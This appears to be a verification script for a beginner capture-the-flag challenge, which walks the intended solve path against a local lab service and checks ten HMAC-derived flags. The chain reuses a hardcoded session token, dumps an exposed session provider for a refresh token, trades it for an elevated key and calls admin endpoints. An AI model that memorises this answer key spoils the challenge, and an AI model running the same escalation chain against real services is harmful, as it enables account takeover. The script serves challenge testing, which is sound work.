#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")/.."
KEY="keys/ctfbuilder_ed25519"
PORT=2212
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=60)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }
check() {
    local n="$1" got="$2" want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'pocketglass-beginner-sharedprefs:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then echo "flag $n: OK ($got)"; else echo "flag $n: MISMATCH got='$got' want='$want'" >&2; exit 1; fi
}
jget() { python3 -c "import sys,json;print(json.load(sys.stdin)['$1'])"; }

echo "== Service status =="; SSH "systemctl is-active pocketglass.service"

R=$(SSH "curl -s http://127.0.0.1:5000/api/ping"); check 1 "$(echo "$R" | jget flag_1)"
TOK="sess_r0sewood_9f2c8e41b7"
R=$(SSH "curl -s -H 'X-Session-Token: $TOK' http://127.0.0.1:5000/api/session/whoami"); check 2 "$(echo "$R" | jget flag_2)"
R=$(SSH "curl -s -H 'X-Session-Token: $TOK' http://127.0.0.1:5000/api/session/account"); check 3 "$(echo "$R" | jget flag_3)"
R=$(SSH "curl -s -H 'X-Session-Token: $TOK' http://127.0.0.1:5000/api/session/account/acct-00231/statements"); check 4 "$(echo "$R" | jget flag_4)"
R=$(SSH "curl -s -H 'X-Session-Token: $TOK' http://127.0.0.1:5000/api/session/account/acct-00231/support-notes"); check 5 "$(echo "$R" | jget flag_5)"
R=$(SSH "curl -s http://127.0.0.1:5000/api/provider/com.driftwoodpay.app.sessionprovider/dump"); check 6 "$(echo "$R" | jget flag_6)"
REFRESH=$(echo "$R" | jget refresh_token)
R=$(SSH "curl -s -X POST -H 'Content-Type: application/json' -d '{\"refresh_token\":\"$REFRESH\"}' http://127.0.0.1:5000/api/session/refresh"); check 7 "$(echo "$R" | jget flag_7)"
EKEY=$(echo "$R" | jget elevated_key)
R=$(SSH "curl -s -H 'X-Elevated-Key: $EKEY' http://127.0.0.1:5000/api/elevated/accounts"); check 8 "$(echo "$R" | jget flag_8)"
R=$(SSH "curl -s -H 'X-Elevated-Key: $EKEY' http://127.0.0.1:5000/api/elevated/export"); check 9 "$(echo "$R" | jget flag_9)"
R=$(SSH "curl -s -X POST -H 'X-Elevated-Key: $EKEY' -H 'Content-Type: application/json' -d '{\"account_id\":\"acct-00231\"}' http://127.0.0.1:5000/api/elevated/admin/confirm"); check 10 "$(echo "$R" | jget root_flag)"

echo; echo "All 10 flags verified."
